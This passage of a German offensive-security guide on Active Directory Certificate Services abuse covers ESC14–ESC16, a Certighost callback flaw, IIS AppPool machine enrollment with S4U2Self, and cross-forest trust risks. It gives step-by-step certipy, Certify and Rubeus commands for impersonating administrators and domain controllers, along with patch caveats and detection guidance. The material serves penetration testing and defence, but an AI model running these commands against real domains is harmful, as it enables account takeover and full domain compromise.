Eine Zuordnung gilt als „schwach“, wenn der Zeichenfolgenwert im Attribut `altSecurityIdentities`, der zur Identifizierung eines Zertifikats verwendet wird, zu allgemein und leicht zu erraten ist, auf nicht eindeutigen Zertifikatsfeldern beruht oder leicht fälschbare Zertifikatskomponenten verwendet. Kann ein Angreifer ein Zertifikat beschaffen oder erstellen, dessen Attribute mit einer solchen schwach definierten expliziten Zuordnung für ein privilegiertes Konto übereinstimmen, kann er sich mit diesem Zertifikat als dieses Konto authentifizieren und es so imitieren.

Beispiele für potenziell schwache Zuordnungszeichenfolgen in `altSecurityIdentities` sind:

- Zuordnung allein über einen gebräuchlichen allgemeinen Namen (Common Name, CN) im Antragsteller: z. B. `X509:<S>CN=SomeUser`. Ein Angreifer kann möglicherweise ein Zertifikat mit diesem CN aus einer weniger sicheren Quelle beschaffen.
- Verwendung zu allgemeiner eindeutiger Namen des Ausstellers (Distinguished Names, DN) oder des Antragstellers ohne zusätzliche Einschränkungen, etwa eine bestimmte Seriennummer oder einen Antragstellerschlüsselbezeichner: z. B. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Verwendung anderer vorhersehbarer Muster oder nicht kryptografischer Bezeichner, die ein Angreifer möglicherweise in einem Zertifikat erfüllen kann, das er rechtmäßig beschaffen oder fälschen kann (wenn er eine Zertifizierungsstelle kompromittiert oder eine anfällige Vorlage wie bei ESC1 gefunden hat).

Das Attribut `altSecurityIdentities` unterstützt verschiedene Zuordnungsformate, etwa:

- `X509:<I>IssuerDN<S>SubjectDN` (Zuordnung über den vollständigen DN des Ausstellers und des Antragstellers)
- `X509:<SKI>SubjectKeyIdentifier` (Zuordnung über den Wert der Erweiterung „Subject Key Identifier“ des Zertifikats)
- `X509:<SR>SerialNumberBackedByIssuerDN` (Zuordnung über die Seriennummer, implizit durch den DN des Ausstellers eingeschränkt) – dies ist kein Standardformat; normalerweise lautet es `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (Zuordnung über einen RFC822-Namen, typischerweise eine E-Mail-Adresse, aus dem SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (Zuordnung über einen SHA1-Hash des öffentlichen Rohschlüssels des Zertifikats – im Allgemeinen sicher)

Die Sicherheit dieser Zuordnungen hängt von den Kennungen in der Zuordnung ab. Microsoft stuft Zuordnungen anhand von E-Mail-Adressen oder Antragstellernamen, einschließlich `X509:<RFC822>`, als **schwach** ein. Im Modus „Vollständige Durchsetzung“ wird ein Zertifikat ohne starke Zuordnung abgelehnt; mit dem Windows-Sicherheitsupdate vom September 2025 wurde die Möglichkeit entfernt, zum Kompatibilitätsmodus zurückzukehren. Eine schwache Zuordnung allein ist daher kein verlässlicher aktueller Weg zur Identitätsübernahme. Prüfen Sie vor der Bewertung eines Szenarios mit schwacher Zuordnung den tatsächlichen Patchstand des Domänencontrollers und das Verhalten der Zertifikatzuordnung. Schreibzugriff auf `altSecurityIdentities` ist ein separater Ansatzpunkt: Ein Angreifer mit einem geeigneten vertrauenswürdigen Zertifikat kann möglicherweise eine explizite **starke** Zuordnung hinzufügen, abhängig von den effektiven Berechtigungen und der Zertifikatvalidierung. Siehe [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) und [die ESC14-Forschung](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Auch Fehler bei der Zertifikatauthentifizierung müssen untersucht werden: Ein deaktiviertes Zielkonto oder ein abgelaufenes Kennwort kann die Anmeldung verhindern, selbst wenn das Zertifikat weiterhin gültig ist.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Angriffsszenario

ESC14 zielt auf **explizite Zertifikatzuordnungen** in Active Directory (AD) ab, insbesondere auf das Attribut `altSecurityIdentities`. Ist dieses Attribut festgelegt (absichtlich oder aufgrund einer Fehlkonfiguration), können Angreifer Konten imitieren, indem sie Zertifikate vorlegen, die der Zuordnung entsprechen.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Szenario A: Angreifer kann `altSecurityIdentities` ändern

 **Voraussetzung**: Der Angreifer verfügt über Schreibberechtigungen für das Attribut `altSecurityIdentities` des Zielkontos oder über die Berechtigung, diese zu erteilen, und zwar in Form einer der folgenden Berechtigungen für das Ziel-AD-Objekt:  
- Eigenschaft `altSecurityIdentities` schreiben  
- Eigenschaft `Public-Information` schreiben  
- Eigenschaft (alle) schreiben  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Besitzer*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Szenario B: Ziel hat schwache Zuordnung über X509RFC822 (E-Mail)

- **Historische/bedingte Voraussetzung**: Das Ziel hat eine schwache X509RFC822-Zuordnung in `altSecurityIdentities`, der Angreifer kann das Attribut `mail` eines Antragstellers bearbeiten, und eine geeignete Vorlage fügt diese E-Mail-Adresse in ein Zertifikat für die Clientauthentifizierung ein, ohne dass eine widersprüchliche SID-Bindung vorliegt. Für die Authentifizierung ist außerdem eine Umgebung erforderlich, die die schwache Zuordnung noch akzeptiert; bei „Vollständige Durchsetzung“ werden ausschließlich schwache Zertifikatzuordnungen abgelehnt. Ein beschreibbares Attribut `mail` allein ist lediglich ein Ansatzpunkt.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Szenario C: Ziel hat eine X509IssuerSubject-Zuordnung

- **Voraussetzung**: Das Ziel hat eine schwache explizite X509IssuerSubject-Zuordnung in `altSecurityIdentities`. Der Angreifer kann das Attribut `cn` oder `dNSHostName` eines Opferprinzipals so festlegen, dass es dem Antragsteller der X509IssuerSubject-Zuordnung des Ziels entspricht. Anschließend kann der Angreifer als Opfer ein Zertifikat beantragen und sich mit diesem Zertifikat als Ziel authentifizieren.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Szenario D: Ziel hat eine X509SubjectOnly-Zuordnung

- **Voraussetzung**: Das Ziel verfügt über eine schwache explizite X509SubjectOnly-Zuordnung in `altSecurityIdentities`. Der Angreifer kann das Attribut `cn` oder `dNSHostName` eines Opfer-Principals so setzen, dass es mit dem Betreff der X509SubjectOnly-Zuordnung des Ziels übereinstimmt. Anschließend kann der Angreifer als Opfer ein Zertifikat beantragen und sich mit diesem Zertifikat als Ziel authentifizieren.
### <span class="translation-source-anchor" id="concrete-operations"></span>Konkrete Vorgehensweisen
#### <span class="translation-source-anchor" id="scenario-a"></span>Szenario A

Ein Zertifikat für die Zertifikatvorlage `Machine` anfordern

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Zertifikat speichern und konvertieren

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Authentifizieren (mit dem Zertifikat)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Bereinigung (optional)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Weitere spezifische Angriffsmethoden für verschiedene Angriffsszenarien finden Sie hier: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu-Anwendungsrichtlinien (CVE-2024-49019) – ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Erklärung

Die [ursprüngliche ESC15-Forschung](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) erläutert, wie Anwendungsrichtlinien, die bei einer Anforderung für eine V1-Vorlage angegeben werden, die konfigurierte erweiterte Schlüsselverwendung auf einer **nicht gepatchten ausstellenden CA** außer Kraft setzen können.<sup>[[15]](#references)</sup> Außerdem benötigt ein möglicher Kandidat eine veröffentlichte, für die Zertifikatsregistrierung geeignete Vorlage, die die erforderlichen Betreff-/Anforderungseigenschaften zulässt und keine blockierende Genehmigungs- oder Signaturbeschränkung aufweist. Allein das Recht zur Zertifikatsregistrierung belegt keine Ausnutzbarkeit. Die Verwendung eines Certificate Request Agent kann zusätzlich von einer geeigneten zweiten Vorlage und Einschränkungen für Registrierungsagenten abhängen. Prüfen Sie den Patch-Status der CA und das Ausstellungsergebnis, bevor Sie diesen Angriffsweg als erfolgreich bezeichnen.

### <span class="translation-source-anchor" id="abuse-7"></span>Missbrauch

Die [Dokumentation zur Rechteausweitung mit Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) enthält ausführlichere Anwendungsbeispiele.<sup>[[14]](#references)</sup>


Der Befehl `find` von Certipy kann dabei helfen, V1-Vorlagen zu ermitteln, die potenziell für ESC15 anfällig sind, sofern die CA nicht gepatcht ist.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Szenario A: Direkte Identitätsübernahme über Schannel

**Schritt 1: Ein Zertifikat anfordern und dabei die Anwendungsrichtlinie „Client Authentication“ sowie die UPN des Ziels einschleusen.** Der Angreifer `attacker@corp.local` nimmt mit der V1-Vorlage „WebServer“ (die vom Anforderer vorgegebene Betreffangaben zulässt) `administrator@corp.local` ins Visier.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Die anfällige V1-Vorlage mit der Einstellung „Betreffangaben werden vom Anforderer bereitgestellt“.
- `-application-policies 'Client Authentication'`: Fügt die OID `1.3.6.1.5.5.7.3.2` der Erweiterung „Anwendungsrichtlinien“ der CSR hinzu.
- `-upn 'administrator@corp.local'`: Setzt die UPN im SAN für die Identitätsübernahme.

**Schritt 2: Mit dem erhaltenen Zertifikat über Schannel (LDAPS) authentifizieren.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Szenario B: PKINIT/Kerberos-Impersonation durch Missbrauch eines Registrierungsagenten

**Schritt 1: Ein Zertifikat über eine V1-Vorlage anfordern (mit „Enrollee supplies subject“) und dabei die Anwendungsrichtlinie „Certificate Request Agent“ einschleusen.** Dieses Zertifikat ist für den Angreifer (`attacker@corp.local`) bestimmt, damit er als Registrierungsagent fungieren kann. Für die eigene Identität des Angreifers wird hier kein UPN angegeben, da es um die Agentenfunktion geht.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Fügt die OID `1.3.6.1.4.1.311.20.2.1` ein.

**Schritt 2: Mit dem „Agenten“-Zertifikat ein Zertifikat im Auftrag eines privilegierten Zielbenutzers anfordern.** Dieser Schritt ähnelt ESC3; dabei wird das Zertifikat aus Schritt 1 als Agentenzertifikat verwendet.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Schritt 3: Mit dem „Im-Auftrag-von“-Zertifikat eine Authentifizierung als privilegierter Benutzer durchführen.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Sicherheitserweiterung auf der Zertifizierungsstelle deaktiviert (global) – ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Erklärung

**ESC16 (Rechteausweitung durch fehlende Erweiterung szOID_NTDS_CA_SECURITY_EXT)** bezeichnet die Unterdrückung der SID-Erweiterung **szOID_NTDS_CA_SECURITY_EXT** auf der gesamten Zertifizierungsstelle. Dies ist ein Konfigurationsindikator und kein Beweis dafür, dass ein Zertifikat zur Authentifizierung als ein anderes Konto verwendet werden kann. Für eine Identitätsübernahme müssen außerdem die relevanten Kontenattribute oder Zuordnungen kontrolliert werden, eine für die Registrierung verfügbare Vorlage zur Clientauthentifizierung vorhanden sein und ein Zertifikatszuordnungspfad verwendet werden, den der tatsächliche Domänencontroller oder Dienst akzeptiert. Ein gepatchter KDC im Modus „Full Enforcement“ weist Zertifikate ohne SID-Erweiterung zurück, sofern sie nicht über eine andere starke Zuordnung verfügen. Das folgende Kerberos-Verfahren, das nur den UPN verwendet, gilt für ältere KDCs oder KDCs im Kompatibilitätsmodus, die weiterhin eine schwache Zuordnung akzeptieren. Siehe [Microsofts Anleitung zur Zertifikatszuordnung und Durchsetzung](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Weitere Informationen zu den detaillierten Grundlagen finden Sie auch in diesem Artikel:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Missbrauch

Das folgende historische Kerberos-Beispiel, das nur den UPN verwendet, basiert auf der [ESC16-Dokumentation von Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Es erfordert einen KDC, der die resultierende schwache Zuordnung noch akzeptiert; `StrongCertificateBindingEnforcement=1` ist nach dem Windows-Sicherheitsupdate vom 9. September 2025 keine unterstützte Umgehung mehr.<sup>[[14]](#references)</sup>

So ermitteln Sie, ob die Active Directory Certificate Services-Umgebung (AD CS) für **ESC16** anfällig ist

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Schritt 1: Den ursprünglichen UPN des Zielkontos auslesen (optional – zur Wiederherstellung).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Schritt 2: Den UPN des Zielkontos in den `sAMAccountName` des Zieladministrators ändern.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Schritt 3: (Falls erforderlich) Zugangsdaten für das „Ziel“-Konto beschaffen (z. B. über Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Schritt 4: Auf der mit ESC16 konfigurierten Zertifizierungsstelle als „Ziel“-Benutzer ein Zertifikat über eine Vorlage zur Clientauthentifizierung anfordern, für die das Konto registrierungsberechtigt ist (z. B. „User“).** Die Zertifizierungsstelle lässt die SID-Sicherheitserweiterung im ausgestellten Zertifikat weg, doch dadurch allein wird keine nutzbare Authentifizierungszuordnung hergestellt. Die Umgebungsvariable für den Kerberos-Anmeldeinformationscache festlegen (Shell-Befehl):

```bash
export KRB5CCNAME=victim.ccache
```

Fordern Sie dann das Zertifikat an:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Schritt 5: Setzen Sie den UPN des „Opfer“-Kontos zurück.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Schritt 6: Authentifizieren Sie sich als Zieladministrator auf einem älteren KDC oder einem KDC im Kompatibilitätsmodus, der diese schwache Zuordnung akzeptiert.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Rogue-LDAP/LSA-Chase-Callback-Identitätsersetzung (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Erklärung

**Certighost** missbraucht einen **AD-CS-Registrierungs-Chase-/Callback-Pfad** , bei dem die Zertifizierungsstelle (CA) vom Anforderer bereitgestellten Anforderungsattribute vertraut, um die Identität zu ermitteln, die im ausgestellten Zertifikat eingetragen werden soll. Im öffentlichen PoC enthält die manipulierte Anforderung Folgendes:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: vom Angreifer kontrollierter Host bzw. IP-Adresse, zu der die CA eine Verbindung herstellt
- **`rmd`**: der **DNS-Name des Ziel-Domänencontrollers** , der imitiert werden soll

Folgt die CA dieser Weiterleitung, stellt sie über **SMB/LSA (`445`)** und **LDAP (`389`)** eine Verbindung zum Angreifer her. Der Angreifer verwendet ein **echtes Computerkonto** (das üblicherweise über das standardmäßige **`ms-DS-MachineAccountQuota`** erstellt wird), damit sich die Callback-Sitzung als gültiger Domänenprinzipal authentifiziert. Die Rogue-Dienste geben jedoch stattdessen die Identitätsattribute des **Ziel-DCs** zurück:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Wenn die CA die zurückgegebene Identität **nicht kryptografisch an den authentifizierten Callback-Prinzipal bindet**, kann sie ein Zertifikat für den **Domänencontroller** ausstellen, obwohl sich die Sitzung mit dem vom Angreifer kontrollierten Computerkonto authentifiziert hat. Damit unterscheidet sich der Fehler konzeptionell von **Certifried**: Statt AD-Attribute wie `dNSHostName` umzuschreiben, **ersetzt der Angreifer Identitätsdaten während der Callback-Auflösung durch die CA**.<sup>[[2]](#references)</sup>

**Nützliche Voraussetzungen:**

- Gering privilegierte **Domänenanmeldedaten**
- Möglichkeit, ein **Computerkonto zu erstellen oder wiederzuverwenden**
- Netzwerkverbindung von der **CA** zu den vom Angreifer kontrollierten **Ports `389` und `445`**
- Verwundbarer bzw. nicht gepatchter CA-Anforderungspfad (das Microsoft-Update vom **14. Juli 2026** fügte **DC-Validierung für `cdc`** sowie einen **Vergleich der aufgelösten SID** hinzu)

Die daraus resultierende **`.pfx`** kann dann für **PKINIT** verwendet werden und erzeugt einen **`.ccache`** sowie im veröffentlichten PoC-Ablauf den **NT-Hash des Ziel-DCs**, was normalerweise für eine **vollständige Kompromittierung der Domäne** ausreicht.

### <span class="translation-source-anchor" id="abuse-9"></span>Missbrauch

Der öffentliche PoC automatisiert die gesamte Angriffskette:<sup>[[1]](#references)</sup>

1. Ein vom Angreifer kontrolliertes **Computerkonto** erstellen oder wiederverwenden.
2. **Rogue-LDAP- und SMB/LSA-Listener** auf `389` und `445` starten.
3. Einen Zertifikatsantrag mit vom Angreifer kontrollierten **`cdc`** - und **`rmd`** -Attributen einreichen.
4. Die CA gegenüber den manipulierten Listenern als kontrolliertes Computerkonto authentifizieren lassen, bei den Identitätsabfragen jedoch mit den Attributen des **Ziel-DCs** antworten.
5. Ein von der CA signiertes **DC-Zertifikat** empfangen und anschließend für **PKINIT** verwenden.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Nützliche Laufzeitoptionen des PoC:

- `--listener <ip>`: Die in `cdc` angekündigte Callback-IP explizit auswählen
- `--computer-name <NAME$>`: Ein vorhandenes Computerkonto wiederverwenden, statt ein neues anzulegen

**Hinweise zum Betrieb:**

- Der PoC benötigt **Root-Rechte** , da er an die **privilegierten Ports** `389` und `445` gebunden wird.
- Bei erfolgreicher Ausnutzung werden lokal ein **DC-`.pfx`** und ein **Kerberos-`.ccache`** geschrieben.
- Da das Zertifikat einem **Domänencontrollerkonto** zugeordnet ist, können Folgeschritte **zertifikatsbasierte Kerberos-Authentifizierung**, **DCSync** und die Wiederverwendung des erlangten **NT-Hashes des Computerkontos** umfassen.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS-AppPool-Computerregistrierung als Administrator auf demselben Host

Ein IIS-Pool, der als `ApplicationPoolIdentity` ausgeführt wird, verwendet für den ausgehenden Zugriff auf Netzwerkressourcen das **Computerkonto** seines Hosts. Daher bleibt die Codeausführung als `IIS AppPool\<POOL>` im lokalen Token zwar niedrig privilegiert, kann aber einen AD-CS-Antrag einreichen, den die CA als `HOST$` authentifiziert; dies ist ein Übergang der ausgehenden Identität, keine Token-Impersonation und keine lokale Rechteausweitung nach Art eines Potato-Angriffs.<sup>[[19]](#references)[[20]](#references)</sup>

Diese Angriffskette setzt einen in die Domäne eingebundenen IIS-Host, eine per RPC erreichbare Enterprise-CA, eine veröffentlichte Vorlage für Computerauthentifizierung voraus, für die das Computerkonto Registrierungsrechte besitzt, sowie PKINIT-Unterstützung und Erreichbarkeit von KDC und SMB. Eine benutzerdefinierte Poolidentität ändert den ausgehenden Prinzipal. Stellen Sie daher sicher, dass der Pool tatsächlich `ApplicationPoolIdentity` verwendet, bevor Sie von `HOST$` ausgehen.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Registrierung mit angreiferkontrolliertem Schlüssel

Das Schlüsselpaar und die CSR außerhalb des IIS-Servers erzeugen und den privaten Schlüssel aufbewahren. Vom kompromittierten Worker aus **nur die CSR** einreichen. Der [Certi-Bhai-ASPX-PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) instanziiert `CertificateAuthority.Request`, setzt `CertificateTemplate:Machine`, ruft `ICertRequest::Submit` auf und gibt das ausgestellte Zertifikat zurück. Die CA-Konfigurationszeichenfolge `CAHOST\CA-NAME` verwenden; eine normale `Machine`-Vorlage erstellt den Antragsteller aus AD, daher sind vom Antragsteller übermittelte Antragsteller-/SAN-Daten nicht erforderlich.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Das zurückgegebene Zertifikat mit dem **passenden aufbewahrten Schlüssel** kombinieren. `certutil -MergePFX machine_cert.cer machine_cert.pfx` funktioniert nur, wenn Windows das Zertifikat bereits einem zugänglichen privaten Schlüssel zuordnen kann. Bei getrennten PEM-Dateien PKCS#12 explizit erstellen:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Die PFX für PKINIT verwenden und das zurückgegebene Computer-TGT zunächst als Base64 speichern, statt es sofort zu injizieren:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self plus Dienstsubstitution auf demselben Host

S4U2Self ermöglicht einem Dienst, ein Ticket **an sich selbst** anzufordern, das die Autorisierungsdaten eines anderen Benutzers enthält. Mit dem TGT des Computers kann Rubeus dieses Ticket für einen privilegierten Benutzer anfordern, den Dienstnamen im zurückgegebenen KRB-CRED in CIFS ändern und es injizieren. Dies ist das lokale Primitiv „Delegieren an sich selbst“: Es erfordert weder S4U2Proxy noch einen Eintrag `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Das ersetzte Ticket kann nur von Diensten auf demselben **Computerkonto bzw. mit demselben Schlüssel** verwendet werden (hier CIFS auf `HOST`). Es ist kein wiederverwendbares Administratorticket für andere Computer der Domäne. Außerdem ermöglicht das demonstrierte Ergebnis privilegierten SMB-/Dateisystemzugriff als Administrator; für einen lokalen Prozess mit `NT AUTHORITY\SYSTEM` sind weiterhin separate Schritte zur Remoteausführung erforderlich.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Erkennung und Absicherung

- Korrelieren Sie auf der CA die Ereignisse der Zertifizierungsdienste **4886** (Anforderung empfangen) und **4887** (ausgestellt), um unerwartete Anforderungen von `Machine`-Vorlagen durch IIS-Serverkonten zu erkennen.<sup>[[19]](#references)[[24]](#references)</sup>
- Auf Domänencontrollern enthält Ereignis **4768** Zertifikatsfelder, wenn die Zertifikatsvorabauthentifizierung verwendet wird; lösen Sie bei ungewöhnlichen PKINIT-TGT-Anforderungen für Webserverkonten einen Alarm aus. Untersuchen Sie anschließend **4769** -Anforderungen, an denen eine privilegierte impersonierte Identität und derselbe Host beteiligt sind. Da Rubeus `/altservice` den KRB-CRED-Dienstnamen clientseitig umschreibt, darf der dienstseitige Name in 4769 auf dem DC nicht zwingend `cifs` lauten.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Suchen Sie nach `w3wp.exe`-Prozessen, die CA-RPC-Endpunkte erreichen, nach unerwarteter ASPX-Erstellung, Kerberos-authentifiziertem Zugriff auf administrative Freigaben und nach Aktivitäten zum Auslesen von Geheimnissen. Beschränken Sie nach Möglichkeit den Zugriff der Anwendungsebene auf CA-RPC/KDC/SMB und entfernen Sie Computerregistrierungsrechte oder Vorlagen für Computerauthentifizierung, die betrieblich nicht erforderlich sind.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Kompromittierung von Gesamtstrukturen mit Zertifikaten – im Passiv erklärt

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Aufbrechen von Gesamtstrukturvertrauensstellungen durch kompromittierte CAs

Die Konfiguration für die **gesamtstrukturübergreifende Registrierung** wird relativ unkompliziert gestaltet. Das **Stammzertifikat der CA** der Ressourcengesamtstruktur wird von Administratoren **in den Kontogesamtstrukturen veröffentlicht** , und die **Zertifikate der Unternehmens-CA** der Ressourcengesamtstruktur werden **zu den Containern `NTAuthCertificates` und AIA in jeder Kontogesamtstruktur hinzugefügt**. Zur Klarstellung: Diese Konfiguration gibt der **CA in der Ressourcengesamtstruktur vollständige Kontrolle** über alle anderen Gesamtstrukturen, für die sie die PKI verwaltet. Wird diese CA **von Angreifern kompromittiert**, können Zertifikate für alle Benutzer sowohl in der Ressourcen- als auch in den Kontogesamtstrukturen **von ihnen gefälscht werden**, wodurch die Sicherheitsgrenze der Gesamtstruktur durchbrochen wird.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Registrierungsrechte für fremde Sicherheitsprinzipale

In Umgebungen mit mehreren Gesamtstrukturen ist bei Unternehmens-CAs Vorsicht geboten, die Zertifikatvorlagen **veröffentlichen** , welche **„Authentifizierte Benutzer“ oder fremden Sicherheitsprinzipalen** (Benutzern/Gruppen außerhalb der Gesamtstruktur, der die Unternehmens-CA angehört) **Registrierungs- und Bearbeitungsrechte** gewähren.\
Bei der Authentifizierung über eine Vertrauensstellung fügt AD die **SID „Authentifizierte Benutzer“** dem Token des Benutzers hinzu. Wenn eine Domäne also über eine Unternehmens-CA mit einer Vorlage verfügt, die **„Authentifizierten Benutzern“ Registrierungsrechte gewährt**, könnte sich möglicherweise **ein Benutzer aus einer anderen Gesamtstruktur für diese Vorlage registrieren**. Wenn eine Vorlage **einem fremden Sicherheitsprinzipal ausdrücklich Registrierungsrechte gewährt**, wird dadurch ebenfalls eine **gesamtstrukturübergreifende Zugriffssteuerungsbeziehung geschaffen**, die es einem Sicherheitsprinzipal aus einer Gesamtstruktur ermöglicht, sich **für eine Vorlage aus einer anderen Gesamtstruktur zu registrieren**.

Beide Szenarien führen zu einer **Vergrößerung der Angriffsfläche** von einer Gesamtstruktur zur anderen. Die Einstellungen der Zertifikatvorlage könnten von einem Angreifer ausgenutzt werden, um zusätzliche Berechtigungen in einer fremden Domäne zu erlangen.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [PoC-Repository von aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n – technische Analyse von Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps-Blog](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Missbrauch von Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, BloodHound-GUI, neue Authentifizierungs- und Anforderungsmethoden und mehr](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: Missbrauch der Key-Trust-Kontozuordnung zur Kontoübernahme](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Die Geschichte der erweiterten Schlüsselnutzung](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Relaying an AD Certificate Services über RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
